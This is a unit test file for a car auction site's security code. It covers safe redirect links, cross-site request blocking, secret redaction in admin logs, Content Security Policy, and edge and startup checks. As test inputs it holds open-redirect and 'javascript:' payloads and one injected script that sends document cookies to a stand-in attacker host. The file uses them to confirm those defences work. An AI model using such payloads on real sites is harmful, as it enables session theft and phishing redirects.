// Security helpers: safe "next" links, refusing requests from other sites, and what goes into the admin log.
// node --experimental-strip-types tests/unit/security.test.mjs
import { ourPage, safePath } from '../../src/lib/safePath.ts';
import { crossSite } from '../../src/lib/csrf.ts';
import { auditDetail } from '../../src/lib/redact.ts';
import { needsSignIn } from '../../src/lib/signinPaths.ts';
import { SECURITY_HEADERS, contentSecurityPolicy, inlineScripts, originOf, ourScripts } from '../../src/lib/webSecurity.ts';
import { SITE_FILE } from '../../src/lib/siteFiles.ts';
import { APP_LINK_PATHS, appleAppSiteAssociation, assetLinks, securityTxt } from '../../src/lib/appLinks.ts';
import { readFileSync, readdirSync } from 'node:fs';

let pass = 0, fail = 0;
const ok = (name, cond, extra = '') => { if (cond) pass++; else { fail++; console.log('FAIL', name, extra); } };

// ---------- ourPage: what a browser kept (the searches it remembers) is only ever a page of ours ----------
ok('ourPage: a page of ours, as it was', ourPage('/auctions?q=hilux#top') === '/auctions?q=hilux#top' && ourPage('/') === '/' && ourPage('/stores/westside-trucks') === '/stores/westside-trucks');
ok('ourPage: written as an address is, once', ourPage('/auctions?q=big truck "x"') === '/auctions?q=big%20truck%20%22x%22' && ourPage('/auctions?q=100%25%20off&make=Citro%C3%ABn') === '/auctions?q=100%25%20off&make=Citro%C3%ABn'
  && ourPage(ourPage('/auctions?q=a b%')) === ourPage('/auctions?q=a b%'));
ok('ourPage: never anything else', ['https://evil.example/x', '//evil.example/x', '/\\evil.example', '\\\\evil.example', '/\u0009/evil.example', 'javascript:alert(1)', ' /auctions', 'auctions', '', '/\ud800', null, undefined, 7, {}].every((x) => ourPage(x) === null));

// ---------- safePath: a "next" link can only go somewhere on this site ----------
ok('safePath: a normal page', safePath('/lot/10432') === '/lot/10432');
ok('safePath: keeps the query and #', safePath('/auctions?q=hilux#top') === '/auctions?q=hilux#top');
ok('safePath: nothing → fallback', safePath(null) === '/account' && safePath('', '/watchlist') === '/watchlist');
for (const bad of ['//evil.example', '//evil.example/x', '/\\evil.example', '\\\\evil.example', 'https://evil.example', 'http:evil.example', 'javascript:alert(1)',
  'evil.example', ' /x', '/\t/evil.example', '/\n/evil.example', '/%0a', 'data:text/html,hi', '///evil.example']) {
  const r = safePath(bad, '/fallback');
  ok(`safePath: ${JSON.stringify(bad)} stays on the site`, r.startsWith('/') && !r.startsWith('//') && !r.startsWith('/\\') && !/evil\.example/.test(r.split('?')[0].slice(0, 2)) && (r === '/fallback' || !r.includes('//')), r);
}
ok('safePath: dot segments resolve on the site', safePath('/a/../../admin') === '/admin');
ok('safePath: encoded slashes stay a path', safePath('/%2F%2Fevil.example').startsWith('/%2F'));

// ---------- crossSite: another site can't use a member's sign-in ----------
// Signed-in areas are matched by whole path segments
ok('sign-in: the member areas need it', ['/account', '/account/store', '/watchlist', '/admin/stores', '/sell/dashboard', '/security/two-step'].every(needsSignIn));
ok('sign-in: public pages that share a prefix stay open', !['/security-policy', '/accounts-help', '/admins', '/sell', '/sell/dashboards', '/', '/lot/1'].some(needsSignIn));

const H = (o) => ({ get: (k) => (k.toLowerCase() in o ? o[k.toLowerCase()] : null) });
const signed = ['sb-abc-auth-token'];
const base = { cookieNames: signed, host: 'tyrebiter.com.au' };
ok('csrf: GET is never blocked', !crossSite({ ...base, method: 'GET', headers: H({ origin: 'https://evil.example' }) }));
ok('csrf: same origin POST allowed', !crossSite({ ...base, method: 'POST', headers: H({ origin: 'https://tyrebiter.com.au', host: 'tyrebiter.com.au' }) }));
ok('csrf: other origin POST blocked', crossSite({ ...base, method: 'POST', headers: H({ origin: 'https://evil.example', host: 'tyrebiter.com.au' }) }));
ok('csrf: look-alike origin blocked', crossSite({ ...base, method: 'POST', headers: H({ origin: 'https://tyrebiter.com.au.evil.example', host: 'tyrebiter.com.au' }) }));
ok('csrf: our own name without https blocked', crossSite({ ...base, method: 'POST', headers: H({ origin: 'http://tyrebiter.com.au', host: 'tyrebiter.com.au', 'x-forwarded-proto': 'https' }) })
  && !crossSite({ ...base, method: 'POST', headers: H({ origin: 'http://localhost:3000', host: 'localhost:3000' }) }));
ok('csrf: origin "null" blocked', crossSite({ ...base, method: 'POST', headers: H({ origin: 'null', host: 'tyrebiter.com.au' }) }));
ok('csrf: behind a proxy uses the forwarded host', !crossSite({ ...base, method: 'DELETE', headers: H({ origin: 'https://tyrebiter.com.au', host: 'internal:3000', 'x-forwarded-host': 'tyrebiter.com.au' }) }));
ok('csrf: no origin but cross-site fetch blocked', crossSite({ ...base, method: 'POST', headers: H({ 'sec-fetch-site': 'cross-site' }) }));
ok('csrf: no origin, same-site subdomain blocked', crossSite({ ...base, method: 'POST', headers: H({ 'sec-fetch-site': 'same-site' }) }));
ok('csrf: no origin, same-origin allowed', !crossSite({ ...base, method: 'POST', headers: H({ 'sec-fetch-site': 'same-origin' }) }));
ok('csrf: no cookie (the app, webhooks) not affected', !crossSite({ cookieNames: [], host: 'x', method: 'POST', headers: H({ origin: 'https://hooks.stripe.com' }) }));
ok('csrf: chunked sign-in cookie counts', crossSite({ cookieNames: ['sb-abc-auth-token.0'], host: 'tyrebiter.com.au', method: 'PUT', headers: H({ origin: 'https://evil.example', host: 'tyrebiter.com.au' }) }));

// ---------- auditDetail: the admin log never keeps secrets ----------
const d = auditDetail({ userId: 'u1', reason: 'x'.repeat(300), bsb: '062000', account: '12345678', payer_account: '1', password: 'p', code: '123456', dob: '1990-01-01', token: 't', api_key: 'k',
  key: 'security', value: { admin_mfa: false, nested: { deep: 1 } }, list: [1, 2, 3], amount: 500, ok: true, licence_number: 'L1' });
ok('audit: ids and amounts kept', d.userId === 'u1' && d.amount === 500 && d.ok === true);
ok('audit: long text cut', d.reason.length === 201);
ok('audit: bank details, passwords, codes, DOB, tokens, licence numbers hidden', ['bsb', 'account', 'payer_account', 'password', 'code', 'dob', 'token', 'api_key', 'licence_number'].every((k) => d[k] === '•••'), JSON.stringify(d));
ok('audit: a setting name is kept', d.key === 'security', d.key);
ok('audit: small objects one level deep', d.value.admin_mfa === false && d.value.nested === '{…}', JSON.stringify(d.value));
ok('audit: lists counted, not copied', d.list === '[3 items]');
ok('audit: not an object → empty', JSON.stringify(auditDetail('x')) === '{}' && JSON.stringify(auditDetail(null)) === '{}' && JSON.stringify(auditDetail([1])) === '{}');
ok("audit: a bank statement uploaded is never kept (it's bank details), its file name is", (() => {
  const a = auditDetail({ name: 'CSVData.csv', statementText: '18/12/2026,"+26.00","FAST TRANSFER FROM L LEDGER TU0000021"' });
  return a.statementText === '•••' && a.name === 'CSVData.csv' && auditDetail({ noAbnStatement: true }).noAbnStatement === true;
})());
ok('audit: at most 30 fields', Object.keys(auditDetail(Object.fromEntries([...Array(50)].map((_, i) => [`f${i}`, i])))).length === 30);

// ---------- the new website's headers (web/src/server.ts) ----------
ok('headers: no framing, no sniffing, no camera', SECURITY_HEADERS['X-Frame-Options'] === 'DENY' && SECURITY_HEADERS['X-Content-Type-Options'] === 'nosniff'
  && /camera=\(\)/.test(SECURITY_HEADERS['Permissions-Policy']) && /geolocation=\(\)/.test(SECURITY_HEADERS['Permissions-Policy']));
const page = `<html><head><script>if(/tb_in=/.test(document.cookie))x()</script><script src="main.js"></script>
<script type="application/json" id="ng-state">{"a":1}</script><script type="application/ld+json">{"@type":"Car"}</script>
<script type="text/javascript" id="ng-event-dispatch-contract">(()=>{})()</script><SCRIPT type='module'>m()</SCRIPT></head></html>`;
const found = inlineScripts(page);
ok('inline scripts: only the code a browser runs', JSON.stringify(found) === JSON.stringify(['if(/tb_in=/.test(document.cookie))x()', '(()=>{})()', 'm()']), JSON.stringify(found));
ok('inline scripts: each ends where a browser ends it', JSON.stringify(inlineScripts('<script>a()</script\t\n x>b()<script>c()</SCRIPT >')) === JSON.stringify(['a()', 'c()']));
ok('inline scripts: none in a plain page', inlineScripts('<p>no scripts</p>').length === 0);
const csp = contentSecurityPolicy(['abc=', 'abc=', 'def='], { https: true, media: ['https://photos.example/storage', 'not a url'] });
ok('policy: each fingerprint once', csp.includes("script-src 'self' 'sha256-abc=' 'sha256-def='"), csp);
ok('policy: never inline scripts or eval', !/script-src[^;]*'unsafe-(inline|eval)'/.test(csp), csp);
ok('policy: framing, plugins, workers and other sites refused, and whatever a browser learns to load tomorrow', ["default-src 'none'", "frame-ancestors 'none'", "object-src 'none'", "worker-src 'none'", "base-uri 'self'", "form-action 'self'", "connect-src 'self'"]
  .every((d) => csp.split('; ').includes(d)), csp);
ok("policy: words never turned into markup but by Angular's own cleaning, and what's refused is told to us", ["require-trusted-types-for 'script'", 'trusted-types angular angular#bundler angular#unsafe-bypass', 'report-uri /api/blocked', 'report-to blocked']
  .every((d) => csp.split('; ').includes(d)) && SECURITY_HEADERS['Reporting-Endpoints'] === 'blocked="/api/blocked"', csp);
// a script that got onto a page any way but ours isn't given a fingerprint, so no browser runs it
const built = new Set(['if(/tb_in=/.test(document.cookie))x()', '(()=>{})()']);
const replay = 'window.__jsaction_bootstrap(document.body,"ng",["click","change"],["focus"]);';
const sorted = ourScripts(`${page}<script>${replay}</script><script>${replay}alert(1)</script><script>fetch("https://evil.example?"+document.cookie)</script>`, built);
ok("whose script it is: only the lines we built, and Angular's own with nothing but events' names in it", JSON.stringify(sorted.ours) === JSON.stringify(['if(/tb_in=/.test(document.cookie))x()', '(()=>{})()', replay])
  && JSON.stringify(sorted.others) === JSON.stringify(['m()', `${replay}alert(1)`, 'fetch("https://evil.example?"+document.cookie)']), JSON.stringify(sorted));
ok('whose script it is: nothing dressed up as it', ['window.__jsaction_bootstrap(document.body,"ng",["click"],[alert(1)]);', 'window.__jsaction_bootstrap(document.body,"ng",[],[]);x()', ' x;window.__jsaction_bootstrap(document.body,"ng",[],[]);', 'window.__jsaction_bootstrap(document.body,"ng",["click"+x()],[]);']
  .every((s) => ourScripts(`<script>${s}</script>`, built).ours.length === 0));
ok('headers: nobody else opens our windows or puts anything of ours in a page of theirs', SECURITY_HEADERS['Cross-Origin-Opener-Policy'] === 'same-origin' && SECURITY_HEADERS['Cross-Origin-Resource-Policy'] === 'same-origin'
  && /payment=\(\)/.test(SECURITY_HEADERS['Permissions-Policy']) && /publickey-credentials-get=\(self\)/.test(SECURITY_HEADERS['Permissions-Policy']));
ok('policy: photos from their own address when it differs', /img-src 'self' data: blob: https:\/\/photos\.example;/.test(csp) && !csp.includes('not a url'), csp);
ok('policy: HTTPS upgrade only on the live site', csp.endsWith('upgrade-insecure-requests') && !contentSecurityPolicy([], { https: false }).includes('upgrade-insecure'));
ok('origin: only web addresses', originOf('https://a.example:8443/x?y') === 'https://a.example:8443' && originOf('javascript:alert(1)') === '' && originOf('') === '');

// ---------- the apps' link files and security.txt ----------
ok('app links: none until the team id is real', appleAppSiteAssociation('') === null && appleAppSiteAssociation('abc') === null && appleAppSiteAssociation('ABCDE12345X') === null);
const aasa = appleAppSiteAssociation(' ABCDE12345 ');
ok('app links: Apple file names the app', aasa.applinks.details[0].appIDs[0] === 'ABCDE12345.au.com.tyrebiter.app' && aasa.webcredentials.apps[0] === 'ABCDE12345.au.com.tyrebiter.app');
const comps = aasa.applinks.details[0].components.map((c) => c['/']);
ok('app links: sections end in *, pages exact', comps.includes('/lot/*') && comps.includes('/account') && comps.includes('/stores') && comps.includes('/stores/*') && comps.length === APP_LINK_PATHS.length, JSON.stringify(comps));
ok('app links: a dispute report and its form open in the apps, which have both', comps.includes('/account/invoices/*') && comps.includes('/account/disputes/*')
  && aasa.applinks.details[0].components.every((c) => !c.exclude));
const fp = Array.from({ length: 32 }, (_, i) => (i * 7 % 256).toString(16).padStart(2, '0')).join(':');
ok('app links: Android file only with real fingerprints', assetLinks('') === null && assetLinks('nonsense') === null && assetLinks(`${fp}, bad`)[0].target.sha256_cert_fingerprints.length === 1);
ok('app links: fingerprints in capitals', assetLinks(fp)[0].target.sha256_cert_fingerprints[0] === fp.toUpperCase());
// the list is the Android app's own (its manifest's App Links), so a page the app opens is never missing
const manifest = readFileSync(new URL('../../android/app/src/main/AndroidManifest.xml', import.meta.url), 'utf8');
const androidPaths = [...manifest.matchAll(/android:(path|pathPrefix)="([^"]+)"/g)].map((m) => m[2]);
ok('app links: the same pages as the Android app', JSON.stringify([...new Set(androidPaths)].sort()) === JSON.stringify([...APP_LINK_PATHS].sort()), JSON.stringify([...new Set(androidPaths)].sort()));
const txt = securityTxt('security@tyrebiter.example', 'https://tyrebiter.example/', new Date('2026-12-19T10:00:00Z'));
ok('security.txt: contact, canonical and policy', txt.includes('Contact: mailto:security@tyrebiter.example') && txt.includes('Canonical: https://tyrebiter.example/.well-known/security.txt')
  && txt.includes('Policy: https://tyrebiter.example/security-policy'), txt);
ok('security.txt: runs out 180 days ahead, at midnight', txt.includes('Expires: 2027-06-17T00:00:00.000Z'), txt);

// ---------- the edge (infra/fastly.tf): what it refuses before it ever reaches us ----------
const fastly = readFileSync(new URL('../../infra/fastly.tf', import.meta.url), 'utf8');
const edgeFile = /^\s*site_file\s*=\s*"(.+)"\s*$/m.exec(fastly)?.[1].replaceAll('\\\\', '\\');
const names = ['/main-ABCD1234.js', '/chunk-ZZ9_a-b1.js', '/styles-QWERTY12.css', '/media/inter-ABCDEFGH.woff2', '/x.js', '/uploads/main-ABCD1234.js', '/main.js', '/lot-photos/a.js', '/main-ABCD1234.js.html', '/%2e%2e/main-ABCD1234.js'];
ok("the edge knows our own files as the website does, and gives nothing else as a script", !!edgeFile && names.every((n) => new RegExp(edgeFile).test(n) === SITE_FILE.test(n)), `${edgeFile} ${SITE_FILE}`);
const strict = /strict_recv\s*=\s*<<-VCL([\s\S]*?)\n\s*VCL/.exec(fastly)?.[1] ?? '';
ok("the edge takes off whatever only we say: nobody can claim to have come through it, or to be somewhere they aren't", ['X-Edge-Secret', 'X-Received', 'X-Geo-Country', 'X-Geo-Region', 'X-For', 'X-Forwarded-For', 'X-Original-URL', 'X-Rewrite-URL', 'Forwarded']
  .every((h) => strict.includes(`unset req.http.${h};`)), strict.slice(0, 400));
ok("the edge: the whole site can be shut there by hand, with no kept copy given, and only other computers' words let by", /table\.lookup\(doors, "shut", "no"\) == "yes"/.test(strict) && /stale\.exists && obj\.status != 604/.test(fastly)
  && /name = "doors"/.test(fastly) && /items\s+= \{ shut = "no" \}\s+manage_items\s+= false/.test(fastly) && !/auth|admin/.test(/== "yes" && req\.url\.path !~ "([^"]+)"/.exec(strict)[1]));
ok('the edge: only what a browser or an app of ours ever asks with', /error 602/.test(strict) && ['GET', 'HEAD', 'POST', 'PUT', 'PATCH', 'DELETE', 'OPTIONS'].every((m) => strict.includes(m)) && !/"TRACE"|"CONNECT"/.test(strict.replace(/#.*/g, '')));

// ---------- a live site that's missing something it can't be safe without never starts (Security/Safe.cs) ----------
const safe = readFileSync(new URL('../../api/src/Tyrebiter.Api/Security/Safe.cs', import.meta.url), 'utf8');
const program = readFileSync(new URL('../../api/src/Tyrebiter.Api/Program.cs', import.meta.url), 'utf8');
ok('the live site: refuses to start in test mode, or without its secrets', ['TestMode', 'Edge:Secret', 'Links:Secret', 'Vault:Key'].every((k) => safe.includes(k)) && (program.match(/Safe\.Check\(/g) ?? []).length === 2);

// our robot takes anything in a page that starts as an event's own script does ("onclick=") for somebody else's doing, and wakes whoever's on call (Early/OurPages.cs):
// so nothing we write starts that way, whatever it's for ("only=" did, and would have woken them every half hour)
const site = new URL('../../web/src/', import.meta.url);
const pages = [...readdirSync(new URL('app/', site), { recursive: true }).map((f) => `app/${f}`).filter((f) => /\.(ts|html)$/.test(f) && !f.endsWith('.spec.ts')), 'index.html'];
const starts = pages.flatMap((f) => [...readFileSync(new URL(f, site), 'utf8').matchAll(/[\s`'"]\[?(?:attr\.)?(on[a-z-]*)=["'`]|\[attr\.(on[a-z-]*)\]/g)].map((m) => `${f}: ${m[1] ?? m[2]}`));
ok('the website: nothing we write on a tag starts as an event does', pages.length > 200 && !starts.length, starts);

console.log(`${pass} passed, ${fail} failed`);
if (fail) process.exit(1);
